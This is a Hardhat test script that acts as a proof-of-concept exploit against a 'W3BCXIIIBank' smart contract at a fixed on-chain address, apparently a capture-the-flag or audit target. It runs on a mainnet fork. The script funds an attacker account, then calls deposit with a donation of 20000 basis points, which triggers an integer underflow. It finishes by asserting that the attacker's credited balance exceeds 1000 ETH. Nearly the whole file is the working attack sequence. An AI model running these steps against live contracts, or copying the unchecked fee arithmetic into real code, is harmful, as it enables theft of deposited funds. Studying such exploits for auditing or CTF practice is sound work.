import { expect } from "chai";
import { ethers, network } from "hardhat";

const W3BCXIIIBANK_ADDRESS = "0xdf34147707762e0B264abbe9F476f02790B9C12C";

describe("W3BCXIIIBank Fork Attack", function () {
  it("Should allow an attacker to exploit the integer underflow vulnerability", async function () {
    // Get a standard test account to use as the attacker
    const [_, attacker] = await ethers.getSigners();

    // Manually set the attacker's balance to 100 ETH to ensure enough funds
    const oneHundredEth = ethers.parseEther("100");
    await network.provider.send("hardhat_setBalance", [
      attacker.address,
      `0x${oneHundredEth.toString(16)}`,
    ]);

    const w3BCXIIIBank = await ethers.getContractAt(
      "W3BCXIIIBank",
      W3BCXIIIBANK_ADDRESS
    );

    // Fund the contract so it can pay the malicious fee
    await attacker.sendTransaction({
      to: W3BCXIIIBANK_ADDRESS,
      value: ethers.parseEther("2"),
      maxFeePerGas: 5000000000, // Set an appropriate gas fee
    });

    const attackDonationBps = 20000;
    const depositAmount = ethers.parseEther("1");

    await w3BCXIIIBank
      .connect(attacker)
      .deposit(attacker.address, attackDonationBps, {
        value: depositAmount,
        maxFeePerGas: 5000000000, // Set an appropriate gas fee
      });

    const attackerBalance = await w3BCXIIIBank.viewDeposit(attacker.address);

    expect(attackerBalance).to.be.gt(ethers.parseEther("1000"));
  });
});